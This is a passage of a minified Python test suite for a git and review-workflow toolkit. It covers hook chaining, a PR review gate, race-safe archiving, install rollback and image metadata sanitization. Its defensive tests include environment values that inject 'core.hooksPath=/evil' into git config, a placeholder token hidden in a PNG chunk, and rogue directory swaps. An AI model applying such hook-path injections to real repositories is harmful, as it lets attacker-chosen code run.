 import wbverify as _wbv;f=c/'hd43';f.mkdir();g=c/'r43';g.mkdir();_stub(f/'pre-push.wb-chained','#!/usr/bin/env python3\nimport pickle, sys\ndef top_fn(x): return x + 1\nassert pickle.loads(pickle.dumps(top_fn))(41) == 42\nsys.exit(0)\n');assert _wbv._invoke_chained_hook_preserving_basename(f/'pre-push.wb-chained',['origin','u'],b'',str(g),dict(os.environ))==0;d=REAL_GIT;e=_ec(c);b=c/'p1-43';a=c/'wt2-43';_g(d,c,e,'init','-q','-b','main',str(b));_g(d,b,e,'config','user.email','t@e.com');_g(d,b,e,'config','user.name','T');(b/'a').write_text('1');_gac(b,e,'init','.');_g(d,b,e,'worktree','add','-q','-b','b2',str(a),'main');(a/'.githooks').mkdir();_stub(a/'.githooks/pre-push','#!/bin/sh\necho SIBLING_TRACKED\n');_g(d,b,e,'config','--local','core.hooksPath',str(a/'.githooks'));i=_wbv._list_all_worktree_roots;_wbv._list_all_worktree_roots=lambda rp,ce,fallback_top='':([fallback_top]if fallback_top else[],False)
 try:
  h=False
  try:_wbv.install_repo_pre_push_hook(b,'/bin/true')
  except RuntimeError:h=True
  assert h and 'SIBLING_TRACKED' in(a/'.githooks/pre-push').read_text()
 finally:_wbv._list_all_worktree_roots=i

def test_fast_r43_review_gate_relevant_remotes_deadline(tmp_path:Path):
 c=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbconf as _wbc;h=_load_script('rg_r43',REPO/'hooks'/'review-gate.py');b=REAL_GIT;e=_ec(c);f=c/'orig43.git';_init_bare(f,e)
 a=c/'pr43';_g(b,c,e,'init','-q','-b','main',str(a));_setup_repo_cfg(a,f,e);(a/'a.rs').write_text('fn a(){}\n');_gac(a,e,'c1','.');_g(b,a,e,'push','-q','-u','origin','main')
 _g(b,a,e,'checkout','-q','-b','feat43','main');(a/'a.rs').write_text('fn a2(){}\n');_gac(a,e,'c2','a.rs');_g(b,a,e,'push','-q','-u','origin','feat43')
 _g(b,a,e,'remote','add','offline-backup','/nonexistent/unreachable/backup43.git');_g(b,a,e,'config','remote.origin.gh-resolved','base')
 i=_wbc.git_common_dir(str(a));j=_run_t([b,'-C',str(a),'rev-parse','main'],e).stdout.strip();k=_run_t([b,'-C',str(a),'rev-parse','HEAD'],e).stdout.strip();l=_run_t([b,'-C',str(a),'rev-parse','HEAD^{tree}'],e).stdout.strip()
 g=os.environ.get('FACTORIO_WB_STATE');os.environ['FACTORIO_WB_STATE']=str(c/'st-rg43')
 try:
  _wbc.write_code_review_marker(i,l,target_commit_oid=k,base_oid=j,kind='code',verdict='ok',authorizes_push=True,has_blockers=False,reviewer='codex',round_num=1)
  d=h.handle({'tool':'shell','cwd':str(a),'session_id':'s43','command':'gh pr create --title "ok" --body "ok"'})
  assert d is None
 finally:
  if g is None:os.environ.pop('FACTORIO_WB_STATE',None)
  else:os.environ['FACTORIO_WB_STATE']=g

def test_fast_r43_preserve_dist_bind_mount_and_inode_alias(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc;a=tp/'wt43';(a/'dist').mkdir(parents=True);(a/'.git').write_text(f"gitdir: {tp/'fakegd'}\n")
 b=b'ARTIFACT_43';(a/'dist/app.bin').write_bytes(b);c=__import__('hashlib').sha256(b).hexdigest()
 d=tp/'alias-preserve43';(d/'dist').mkdir(parents=True);os.link(a/'dist/app.bin',d/'dist/app.bin')
 e={'ok':False,'unique':[{'rel_path':'dist/app.bin','src_path':str(a/'dist/app.bin'),'sha256':c,'is_exec':False,'bytes':len(b),'reason':'missing-in-primary'}],'unsafe':[],'primary_repo':''}
 f,_,g=_wbc.preserve_dist_artifacts(a,e,d)
 assert not f and g
 h,_,i=_wbc.preserve_dist_artifacts(a,e,tp/'mnt-preserve43',_mountinfo_text=f'99 1 259:2 /wt43/sub {tp/"mnt-preserve43"} rw - ext4 /dev/nvme0n1p2 rw\n88 1 259:2 / {tp} rw - ext4 /dev/nvme0n1p2 rw\n')
 assert not h and i

def test_fast_r43_wb_status_git_env_isolation(tmp_path):
 a=tmp_path;g=_load_script('wbs_r43',REPO/'bin'/'wb-status');b=REAL_GIT;e=_ec(a);c=a/'ra43';d=a/'rb43'
 for r in(c,d):_g(b,a,e,'init','-q','-b','main',str(r));_g(b,r,e,'config','user.email','t@e.com');_g(b,r,e,'config','user.name','T');(r/'f').write_text(r.name);_gac(r,e,'c','.')
 h=_run_t([b,'-C',str(c),'rev-parse','HEAD'],e).stdout.strip();f=os.environ.get('GIT_DIR');os.environ['GIT_DIR']=str(d/'.git')
 try:i,j,_=g._run_line_checked(['git','-C',str(c),'rev-parse','HEAD'])
 finally:
  if f is None:os.environ.pop('GIT_DIR',None)
  else:os.environ['GIT_DIR']=f
 assert i==0 and j==h


def test_fast_r44_archive_quarantine_unscanned_dest(tmp_path):
 tp=tmp_path;arch_mod=_load_script('arch_r44',REPO/'bin'/'wb-archive-lab')
 for hook_kw in('_before_exchange_hook','_at_exchange_syscall_hook'):
  sub=tp/hook_kw;v=sub/'vault';(v/'Plans').mkdir(parents=True);s=sub/'s';s.mkdir();(s/'ok.txt').write_text('NEW\n');d=v/'Plans/d';d.mkdir();(d/'old.txt').write_text('PRECIOUS_OLD\n');rogue=sub/'rogue';rogue.mkdir();(rogue/'evil.txt').write_text('UNSCANNED\n');st_d=sub/'st'
  def _swap(sr=st_d/'archive-stage',pk=sub/'parked',rg=rogue):
   stgs=[p for p in sr.iterdir()if '.wb-stage-' in p.name];assert len(stgs)==1;os.rename(stgs[0],pk);os.rename(rg,stgs[0])
  old_e={k:os.environ.get(k)for k in('HOME','VAULT_DIR','FACTORIO_WB_STATE')};os.environ.update({'HOME':str(sub),'VAULT_DIR':str(v),'FACTORIO_WB_STATE':str(st_d)})
  try:rc=arch_mod.main([str(s),str(d),'--overwrite'],**{hook_kw:_swap})
  finally:
   for k,val in old_e.items():
    if val is None:os.environ.pop(k,None)
    else:os.environ[k]=val
  assert rc==2 and(d/'old.txt').read_text()=='PRECIOUS_OLD\n' and(not(d/'evil.txt').exists())and(not list(v.rglob('evil.txt')))

def test_fast_r44_primary_dist_bind_mount_blocked(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc;prim=tp/'prim44';a=tp/'wt44';(prim/'dist').mkdir(parents=True);(a/'dist').mkdir(parents=True);(a/'.git').write_text(f"gitdir: {tp/'gd44'}\n")
 (a/'dist/app.bin').write_bytes(b'ONLY_COPY');os.link(a/'dist/app.bin',prim/'dist/app.bin')
 b=_wbc.inspect_unique_dist_artifacts(a,primary_repo=prim)
 assert not b['ok']and len(b['unique'])==1
 (prim/'dist/app.bin').unlink();(prim/'dist/app.bin').write_bytes(b'ONLY_COPY')
 d=f'99 1 259:2 /wt44/dist {prim/"dist"} rw - ext4 /dev/nvme0n1p2 rw\n88 1 259:2 / {tp} rw - ext4 /dev/nvme0n1p2 rw\n'
 c=_wbc.inspect_unique_dist_artifacts(a,primary_repo=prim,_mountinfo_text=d)
 assert not c['ok']and len(c['unique'])==1

def test_fast_r44_python_hook_mp_spawn(tmp_path):
 b=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv;a=b/'hd44';a.mkdir();c=b/'r44';c.mkdir();_stub(a/'pre-push','#!/bin/sh\n# factorio-workbench-managed-pre-push-v1\nexec /bin/true run --invoked-hook "$0" -- "$@"\n');_stub(a/'pre-push.wb-chained','#!/usr/bin/env python3\nimport multiprocessing as mp, os, sys\ndef sq(v): return v * v\nif __name__ == "__main__":\n assert os.path.basename(sys.argv[0]) == "pre-push"\n ctx = mp.get_context("spawn")\n with ctx.Pool(1) as pool:\n  assert pool.apply(sq, (7,)) == 49\n sys.exit(0)\n');assert _wbv._invoke_chained_hook_preserving_basename(a/'pre-push.wb-chained',['origin','u'],b'',str(c),dict(os.environ))==0

def _fast_no_orca(h):
 (h/'.local/bin').mkdir(parents=True,exist_ok=True)
 for a in('orca','orca-ide'):_stub(h/'.local/bin'/a,'#!/bin/sh\nexit 0\n')

def test_fast_r44_systemd_activation_fail_and_cargo_conc(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 for sp in(str(REPO),str(REPO/'lib')):
  if sp not in _sys.path:_sys.path.insert(0,sp)
 import install as _inst;h1=tp/'h1-44';_fast_no_orca(h1);e1=_ec(h1);sc=tp/'sc44';sc.mkdir()
 _stub(sc/'systemctl','#!/bin/sh\ncase "$*" in *enable*) exit 1;; *) exit 0;; esac\n')
 assert _run_t([str(REPO/'install.sh'),'--systemd'],dict(e1,PATH=f"{sc}:{e1['PATH']}")).returncode!=0
 assert not(h1/'.local/share/factorio-workbench/install-state.json').exists()
 h2=tp/'h2-44';_fast_no_orca(h2);e2=_ec(h2);(h2/'.cargo').mkdir(parents=True);ccfg=h2/'.cargo/config.toml';ccfg.write_text('[net]\nretry = 2\n')
 saved={k:os.environ.get(k)for k in('HOME','XDG_CONFIG_HOME','XDG_DATA_HOME','CODEX_HOME','GEMINI_CLI_HOME','FACTORIO_WB_STATE','PATH')}
 for k in('HOME','XDG_CONFIG_HOME','XDG_DATA_HOME','CODEX_HOME','GEMINI_CLI_HOME','PATH'):
  if k in e2:os.environ[k]=e2[k]
 os.environ['FACTORIO_WB_STATE']=str(h2/'.local/share/factorio-workbench/state')
 def _conc_cargo(p:Path):
  if p.name=='config.toml':p.write_text('[net]\nretry = 99\n# USER_CARGO_EDIT\n')
 try:import argparse as _ap;rc_c=_inst.run_install_with_rollback(_ap.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False),_before_replace_hook=_conc_cargo)
 finally:
  for k,v in saved.items():
   if v is None:os.environ.pop(k,None)
   else:os.environ[k]=v
 assert rc_c!=0 and 'USER_CARGO_EDIT' in ccfg.read_text()

def test_fast_r44_visual_png_validation_and_ztxt_secret(tmp_path):
 tp=tmp_path;import struct,zlib;_a=_load_script('cr_r44',REPO/'bin'/'cross-review')
 def _ch(t,d):
  return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&4294967295)
 _g=_ch(b'IHDR',struct.pack('>IIBBBBB',1,1,8,2,0,0,0));_h=_ch(b'IDAT',zlib.compress(b'\x00\x11"3'));_i=_ch(b'IEND',b'');_b=tp/'trunc.png';_b.write_bytes(b'\x89PNG\r\n\x1a\n'+_g[:14]);_e=False
 try:_a.prepare_visual_attachments([],[str(_b)])
 except ValueError:_e=True
 assert _e;tok='ghp_'+'Z'*34;_l=_ch(b'zTXt',b'Comment\x00\x00'+zlib.compress(f'leak={tok}'.encode('ascii')));_f=tp/'zsec.png';_f.write_bytes(b'\x89PNG\r\n\x1a\n'+_g+_l+_h+_i);_c=False
 try:_a.prepare_visual_attachments([],[str(_f)])
 except _a._SecretDetectedError:_c=True
 assert _c;_d=_ch(b'tEXt',b'Author\x00Alice');_j=tp/'ok.png';_j.write_bytes(b'\x89PNG\r\n\x1a\n'+_g+_d+_h+_i);_k,_=_a.prepare_visual_attachments([],[str(_j)]);assert len(_k)==1 and b'Alice' not in _k[0][1]

def test_fast_r44_review_gate_get_url_shared_deadline(tmp_path:Path):
 c=tmp_path;import time as _tm;f=_load_script('rg_r44',REPO/'hooks'/'review-gate.py');real_git=REAL_GIT;e=_ec(c);b=c/'b44.git';_init_bare(b,e)
 a=c/'pr44';_g(real_git,c,e,'init','-q','-b','main',str(a));_setup_repo_cfg(a,b,e);(a/'a').write_text('1');_gac(a,e,'c1','.');_g(real_git,a,e,'push','-q','-u','origin','main')
 _g(real_git,a,e,'checkout','-q','-b','feat44','main');(a/'a').write_text('2');_gac(a,e,'c2','a');_g(real_git,a,e,'push','-q','-u','origin','feat44')
 for i in range(4):_g(real_git,a,e,'remote','add',f'f{i}',str(b));_g(real_git,a,e,'config',f'remote.f{i}.gh-resolved',f'u/r{i}')
 _g(real_git,a,e,'config','remote.origin.gh-resolved','base');f._PR_GATE_BUDGET_S=0.25
 slow_git=c/'sgit';slow_git.mkdir();_stub(slow_git/'git',f'#!/bin/sh\ncase "$*" in *"symbolic-ref"*|*"config"*|*"remote get-url"*) sleep 0.12;; esac\nexec {real_git!r} "$@"\n')
 old_p=os.environ.get('PATH');os.environ['PATH']=f"{slow_git}:{old_p}";g=_tm.monotonic()
 try:d=f.handle({'tool':'shell','cwd':str(a),'session_id':'s44','command':'gh pr create --title "t" --body "b"'})
 finally:os.environ['PATH']=old_p or ''
 assert d is not None and d.get('decision')=='deny' and(_tm.monotonic()-g)<0.85

def test_fast_r45_archive_exchange_all_three_cases(tmp_path:Path):
 tp=tmp_path;am=_load_script('arch_r45',REPO/'bin'/'wb-archive-lab')
 for mode in('both_mismatch','rev_fail','inplace_mut'):
  sub=tp/mode;v=sub/'vault';(v/'Plans').mkdir(parents=True);s=sub/'s';s.mkdir();(s/'ok.txt').write_text('NEW\n')
  d=v/'Plans/d';d.mkdir();(d/'old.txt').write_text('PRECIOUS_OLD\n');rg1=sub/'rg1';rg1.mkdir();(rg1/'evil.txt').write_text('EVIL1\n');rg2=sub/'rg2';rg2.mkdir();(rg2/'evil2.txt').write_text('EVIL2\n');st=sub/'st'
  orig_ex=am._linux_rename_exchange;calls=[0]
  def _ex_wrap(*a,_m=mode,_ox=orig_ex,_c=calls,**kw):
   _c[0]+=1
   if _m=='rev_fail' and _c[0]>=2:return(False,5)
   return _ox(*a,**kw)
  def _hook(_m=mode,sr=st/'archive-stage',dd=d,r1=rg1,r2=rg2,pk=sub/'pk',pk2=sub/'pk2'):
   stgs=[p for p in sr.iterdir()if '.wb-stage-' in p.name];assert len(stgs)==1
   if _m=='inplace_mut':(stgs[0]/'ok.txt').write_text('MUTATED_AT_SYSCALL\n');(stgs[0]/'sneak.txt').write_text('UNSCANNED\n')
   elif _m=='rev_fail':os.rename(stgs[0],pk);os.rename(r1,stgs[0])
   else:os.rename(stgs[0],pk);os.rename(r1,stgs[0]);os.rename(dd,pk2);os.rename(r2,dd)
  old_e={k:os.environ.get(k)for k in('HOME','VAULT_DIR','FACTORIO_WB_STATE')};os.environ.update({'HOME':str(sub),'VAULT_DIR':str(v),'FACTORIO_WB_STATE':str(st)});am._linux_rename_exchange=_ex_wrap
  try:rc=am.main([str(s),str(d),'--overwrite'],_at_exchange_syscall_hook=_hook)
  finally:
   am._linux_rename_exchange=orig_ex
   for k,val in old_e.items():
    if val is None:os.environ.pop(k,None)
    else:os.environ[k]=val
  assert rc==2 and not list(v.rglob('evil*.txt'))and not list(v.rglob('sneak.txt'))and any(p.read_text()=='PRECIOUS_OLD\n' for p in sub.rglob('old.txt'))

def test_fast_r45_install_unmanaged_dir_and_systemd_states(tmp_path:Path):
 b=tmp_path;import sys as _sys
 for e in(str(REPO),str(REPO/'lib')):
  if e not in _sys.path:_sys.path.insert(0,e)
 import install as _inst;c=b/'h1';_fast_no_orca(c);i=_ec(c);a=c/'.agents/skills/cross-review';a.mkdir(parents=True);(a/'SKILL.md').write_text('# old\n');(a/'custom_user.md').write_text('KEEP_ME\n')
 assert _run_t([str(REPO/'install.sh')],i).returncode!=0
 assert(a/'custom_user.md').read_text()=='KEEP_ME\n'
 j=b/'h2';k=_ec(j);d=b/'emptyb';d.mkdir()
 for f in('python3','git','sh'):
  g=__import__('shutil').which(f)
  if g:(d/f).symlink_to(g)
 assert _run_t([str(REPO/'install.sh'),'--systemd'],dict(k,PATH=str(d))).returncode!=0
 h=b/'h3';_fast_no_orca(h);e3=_ec(h);sc=b/'sc';sc.mkdir();st=b/'st';st.mkdir();(st/'vault-backup.timer.state').write_text('enabled-runtime')
 _stub(sc/'systemctl',f"#!/usr/bin/env python3\nimport pathlib,sys\nst=pathlib.Path({str(st)!r});a=[x for x in sys.argv[1:]if x!='--user'];cmd=a[0]if a else '';rt='--runtime' in a;us=[x for x in a[1:]if not x.startswith('-')]\nif cmd=='is-enabled':\n sf=st/f'{{us[0]}}.state'\n v=sf.read_text().strip()if sf.exists()else 'disabled'\n print(v);sys.exit(0 if v.startswith('enabled')else 1)\nif cmd=='is-active':sys.exit(0 if(st/f'{{us[0]}}.act').exists()else 1)\nif cmd=='enable':\n for u in us:(st/f'{{u}}.state').write_text('enabled-runtime' if rt else 'enabled');('--now' in a)and(st/f'{{u}}.act').write_text('1')\nif cmd=='disable':\n for u in us:(st/f'{{u}}.state').unlink(missing_ok=True)\nif cmd=='stop':\n for u in us:(st/f'{{u}}.act').unlink(missing_ok=True)\nsys.exit(0)\n")
 assert _run_t([str(REPO/'install.sh'),'--systemd','--check-after'],dict(e3,PATH=f"{sc}:{e3['PATH']}",WB_SIMULATE_CHECK_FAIL='1')).returncode!=0
 assert(st/'vault-backup.timer.state').read_text()=='enabled-runtime'

def test_fast_r45_visual_jpeg_gif_webp_sanitization(tmp_path:Path):
 tp=tmp_path;import struct,zlib;cr=_load_script('cr_r45',REPO/'bin'/'cross-review')
 base_jpg=(b'\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x02\x00\x00\x01\x00\x01\x00\x00\xff\xdb\x00C\x00\x08\x04\x04\x04\x04\x04\x05\x05\x05\x05\x05\x05\x06\x06\x06\x06\x06\x06\x06\x06\x06\x06\x06\x06\x06\x07\x07\x07\x08\x08\x08\x07\x07\x07\x06\x06\x07\x07\x08\x08\x08\x08\t\t\t\x08\x08\x08\x08\t\t\n\n\n\x0c\x0c\x0b\x0b\x0e\x0e\x0e\x11\x11\x14\xff\xc4\x00L\x00\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x06\x01\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x06\x07\x10\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x11\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xc0\x00\x11\x08\x00\x02\x00\x02\x03\x01"\x00\x02\x11\x00\x03\x11\x00')
 sos_j=b'\xff\xda\x00\x0c\x03\x01\x00\x02\x11\x03\x11\x00?\x00\x8b\x00M\x7f\x7f';com=b'\xff\xfe\x00\x09SECRET1'
 jpg=tp/'p.jpg';jpg.write_bytes(base_jpg+sos_j+com+sos_j+b'\xff\xd9')
 _j,_=cr.prepare_visual_attachments([],[str(jpg)]);assert b'SECRET1' not in _j[0][1]
 _b=tp/'bad.gif';_b.write_bytes(b'GIF89a'+struct.pack('<HHBBB',1,1,0,0,0)+b'\x2c'+struct.pack('<HHHHB',0,0,2,2,0)+b'\x02\x02\x44\x01\x00\x3b')
 _e=False
 try:cr.prepare_visual_attachments([],[str(_b)])
 except ValueError:_e=True
 assert _e
 _c=tp/'ok.gif';_c.write_bytes(b'GIF89a'+struct.pack('<HHBBB',1,1,0,0,0)+b'\x21\xfe\x05STRIP\x00\x2c'+struct.pack('<HHHHB',0,0,1,1,0)+b'\x02\x02\x44\x01\x00\x3b')
 _k,_=cr.prepare_visual_attachments([],[str(_c)]);assert b'STRIP' not in _k[0][1]
 _a=b'VP8X'+struct.pack('<I',10)+b'\x0c\x00\x00\x00\x01\x00\x00\x01\x00\x00';_d=tp/'bad.webp';_d.write_bytes(b'RIFF'+struct.pack('<I',4+len(_a))+b'WEBP'+_a)
 _f=False
 try:cr.prepare_visual_attachments([],[str(_d)])
 except ValueError:_f=True
 assert _f
 vp8l_real=b'VP8L\x0f\x00\x00\x00/\x01@\x00\x00\x07\x10\xf5\x8f\xfe\x07"\xa2\xff\x01\x00';_m=b'EXIF'+struct.pack('<I',4)+b'META';_g=b'WEBP'+_a+vp8l_real+_m;_h=tp/'ok.webp';_h.write_bytes(b'RIFF'+struct.pack('<I',len(_g))+_g)
 _i,_=cr.prepare_visual_attachments([],[str(_h)]);assert b'META' not in _i[0][1]and(_i[0][1][20]&0x0c)==0
 def _pch(t,d):return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&0xffffffff)
 bad_png=tp/'bad_raster.png';bad_png.write_bytes(b'\x89PNG\r\n\x1a\n'+_pch(b'IHDR',struct.pack('>IIBBBBB',4,4,8,2,0,0,0))+_pch(b'IDAT',zlib.compress(b'\x00\x11\x22\x33'))+_pch(b'IEND',b''))
 p_err=False
 try:cr.prepare_visual_attachments([],[str(bad_png)])
 except ValueError:p_err=True
 assert p_err

def test_fast_r45_nested_and_bare_repo_hook_preservation(tmp_path):
 d=tmp_path;h=d/'h';_fast_no_orca(h);e=_ec(h);c=REAL_GIT;a=h/'code/projects/org/app';b=h/'code/git/srv.git';a.parent.mkdir(parents=True);b.parent.mkdir(parents=True);_g(c,d,e,'init','-q','-b','main',str(a));_stub(a/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');_g(c,d,e,'init','-q','--bare','-b','main',str(b));_stub(b/'hooks/proc-receive','#!/bin/sh\nexit 0\n');_inst_ok(e);assert _run_t([c,'-C',str(a),'config','--local','--get','core.hooksPath'],e).stdout.strip()==str((a/'.git/hooks').resolve());assert _run_t([c,'--git-dir',str(b),'config','--local','--get','core.hooksPath'],e).stdout.strip()==str((b/'hooks').resolve())

def test_fast_r45_mountinfo_fail_closed_and_git_config_scrub(tmp_path):
 tp=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc,wbconf as _wbcf;orig_open=open
 def _deny_mi(f,*a,**kw):
  if str(f)=='/proc/self/mountinfo':raise PermissionError('blocked')
  return orig_open(f,*a,**kw)
 import builtins as _bi;_bi.open=_deny_mi
 try:err_m=_wbc._check_bind_mount_alias(str(tp),[str(tp/'wt')])
 finally:_bi.open=orig_open
 assert err_m is not None;scrubbed=_wbcf.scrub_git_context_env({'PATH':'/bin','GIT_DIR':'/x','GIT_NAMESPACE':'ns','GIT_CONFIG_PARAMETERS':"'core.hooksPath=/evil'",'GIT_CONFIG_COUNT':'1','GIT_CONFIG_KEY_0':'core.hooksPath','GIT_CONFIG_VALUE_0':'/evil'});assert 'GIT_NAMESPACE' not in scrubbed and 'GIT_CONFIG_PARAMETERS' not in scrubbed and('GIT_CONFIG_COUNT' not in scrubbed)and('GIT_CONFIG_KEY_0' not in scrubbed)and(scrubbed['PATH']=='/bin')

def test_fast_r46_uninstall_skill_symlink_and_missing_repo_skill(tmp_path):
 f=tmp_path;h=f/'h';_fast_no_orca(h);e=_ec(h);_inst_ok(e);d=f/'outside';d.mkdir();g=d/'SKILL.md';g.write_text('OUTSIDE_SAFE\n');b=h/'.agents/skills/cross-review';(b/'SKILL.md').unlink();b.rmdir();b.mkdir();(b/'sub').symlink_to(d);a=h/'.agents/skills/retired-old-skill';a.mkdir(parents=True);(a/'SKILL.md').write_text('# retired\n');(a/'custom.md').write_text('KEEP_RETIRED_CUSTOM\n');i=h/'.local/share/factorio-workbench/install-state.json';c=json.loads(i.read_text());c['skills'].append(str(a));c.setdefault('skill_files',{})[str(b)]={'sub/SKILL.md':'a'*64};c['skill_files'][str(a)]={'SKILL.md':__import__('hashlib').sha256(b'# retired\n').hexdigest()};i.write_text(json.dumps(c));assert _rc0([str(REPO/'install.sh'),'uninstall'],e);assert g.read_text()=='OUTSIDE_SAFE\n' and(a/'custom.md').read_text()=='KEEP_RETIRED_CUSTOM\n' and(not(a/'SKILL.md').exists())

def test_fast_r46_archive_before_cleanup_dest_mutation(tmp_path):
 tp=tmp_path;am=_load_script('arch_r46',REPO/'bin'/'wb-archive-lab');v=tp/'vault';(v/'Plans').mkdir(parents=True);s=tp/'s';s.mkdir();(s/'ok.txt').write_text('NEW\n');d=v/'Plans/d';d.mkdir();(d/'old.txt').write_text('PRECIOUS_OLD\n');st=tp/'st'
 def _corrupt_pub():
  (d/'ok.txt').unlink()
 old_e={k:os.environ.get(k)for k in('HOME','VAULT_DIR','FACTORIO_WB_STATE')};os.environ.update({'HOME':str(tp),'VAULT_DIR':str(v),'FACTORIO_WB_STATE':str(st)})
 try:rc=am.main([str(s),str(d),'--overwrite'],_before_cleanup_hook=_corrupt_pub)
 finally:
  for k,val in old_e.items():
   if val is None:os.environ.pop(k,None)
   else:os.environ[k]=val
 assert rc==2 and any((p.read_text()=='PRECIOUS_OLD\n' for p in tp.rglob('old.txt')))

def test_fast_r46_vault_manifest_enforced_and_deep_nested_repo(tmp_path:Path):
 c=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbverify as _wbv;h=c/'h';_fast_no_orca(h);e=_ec(h);a=REAL_GIT;b=h/'code/company/product/team/group/service/sub/repo';b.parent.mkdir(parents=True)
 _g(a,c,e,'init','-q','-b','main',str(b));_stub(b/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');_inst_ok(e)
 assert _run_t([a,'-C',str(b),'config','--local','--get','core.hooksPath'],e).stdout.strip()==str((b/'.git/hooks').resolve())
 v=h/'vault';d=c/'vb.git';_init_bare(d,e);_g(a,c,e,'init','-q','-b','main',str(v));_setup_repo_cfg(v,d,e);(v/'Note.md').write_text('# ok\n');_gac(v,e,'n','Note.md')
 ho=_run_t([a,'-C',str(v),'rev-parse','HEAD'],e).stdout.strip();cfg={'vault_dir':str(v)}
 assert _wbv.evaluate_workbench_pre_push(str(v),f"refs/heads/main {ho} refs/heads/main {'0'*40}\n".encode(),env=e,cfg=cfg)[0]==0
 (v/'ARCHIVE_MANIFEST.json').write_text(json.dumps({'files':['gone.png'],'assets':[{'path':'gone.png','sha256':'b'*64,'bytes':10,'executable':False}]}));_gac(v,e,'bad','ARCHIVE_MANIFEST.json')
 ho2=_run_t([a,'-C',str(v),'rev-parse','HEAD'],e).stdout.strip()
 assert _wbv.evaluate_workbench_pre_push(str(v),f"refs/heads/main {ho2} refs/heads/main {ho}\n".encode(),env=e,cfg=cfg)[0]!=0

def test_fast_w1_r2_blocker_consumes_r1_receipt(tmp_path):
 b=tmp_path;a=_load_script('cr_r46w1',REPO/'bin'/'cross-review');f=b/'plan.md';f.write_text('# Plan\n');c=b/'n.md';c.write_text('notes\n');e=b/'st';d=os.environ.get('FACTORIO_WB_STATE');os.environ['FACTORIO_WB_STATE']=str(e)
 try:
  a.write_marker([str(f)],'codex','plan','Verdict: ISSUES\n### Major\n- fix x\n',round_num=1,verdict='issues',has_blockers=False,opposite_family_ok=True);assert a._has_prior_round1_evidence('plan','','',[str(f)],str(c))is True;a.write_marker([str(f)],'codex','plan','Verdict: ISSUES\n### Blocker\n- broken y\n',round_num=2,verdict='issues',has_blockers=True,opposite_family_ok=True);assert a._has_prior_round1_evidence('plan','','',[str(f)],str(c))is False
 finally:
  if d is None:
   os.environ.pop('FACTORIO_WB_STATE',None)
  else:
   os.environ['FACTORIO_WB_STATE']=d

def test_fast_w3_w5_w6_w7_subsystem_smoke(tmp_path:Path):
 f=tmp_path;import sys as _sys,time as _tm
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbhook as _wbh,wbmemory as _wbm,wbvault as _wbv;a=_load_script('wbr_fw3',REPO/'bin'/'wb-run');c=_load_script('wbs_fw7',REPO/'bin'/'wb-status')
 h=a.extract_selected_adapter_records('INFO bevy_render::renderer: AdapterInfo { name: "llvmpipe", device_type: Cpu, driver: "llvmpipe", backend: Vulkan }')
 assert a.verify_adapter_records('bevy-lavapipe',h)[0]is True and a.verify_adapter_records('bevy-vulkan',h)[0]is False
 g=f/'mem';g.mkdir(mode=0o700);(g/'m1.md').write_text('---\nname: Subagent slicing\ntype: feedback\nscope: global\ntags: subagent, worker\n---\nSplit subagent tracks touching >5 files.\n')
 i=_load_script('mi_fw5',REPO/'hooks'/'memory-inject.py');k=os.environ.get('FACTORIO_WB_MEMORY_DIR');l=os.environ.get('WB_REVIEW_SANDBOX');m=os.environ.get('FACTORIO_WB_STATE');os.environ['FACTORIO_WB_MEMORY_DIR']=str(g);os.environ['FACTORIO_WB_STATE']=str(f/'mst');os.environ['WB_REVIEW_SANDBOX']='1'
 try:
  assert i.handle({'event':'prompt','prompt':'spawn subagent','session_id':'s1'})is None
  os.environ.pop('WB_REVIEW_SANDBOX',None)
  assert i.handle({'event':'prompt','prompt':'spawn subagent','session_id':'s1'})is not None
 finally:
  for d,e in(('FACTORIO_WB_MEMORY_DIR',k),('WB_REVIEW_SANDBOX',l),('FACTORIO_WB_STATE',m)):
   if e is None:os.environ.pop(d,None)
   else:os.environ[d]=e
 b=f/'vault';(b/'Projects').mkdir(parents=True);(b/'Projects/T.md').write_text('# T\n## Next session (start here)\n- **2026-12-27 | Keep**\n  ```md\n  - **2026-12-01 | InsideFence**\n  ```\n- **2026-12-10 | ArchiveMe**\n')
 n,_=_wbv.compact_project(str(b),'T');assert n==0 and 'InsideFence' in(b/'Projects/T.md').read_text()and 'ArchiveMe' in(b/'Projects/T - History.md').read_text()
 j=f/'timings.log';now_s=_tm.strftime('%Y-%m-%dT%H:%M:%S');j.write_text(''.join(f'{now_s}\twait-guard.sh\tpre_tool\tquiet\t0\t1.2\t0.4\n' for _ in range(9000)))
 assert _wbh.timing_summary(hours=24,path=str(j),deadline_mono=_tm.perf_counter()-0.01)is None
 o=c._Deadline(_tm.perf_counter()-1.0,10.0,deep=False);rt_lines=c.section_runtime({'vault_dir':str(b)},dl=o)
 assert any('deferred' in ln for ln in rt_lines)

def test_fast_r47_install_modified_skill_preserved_on_install_and_uninstall(tmp_path):
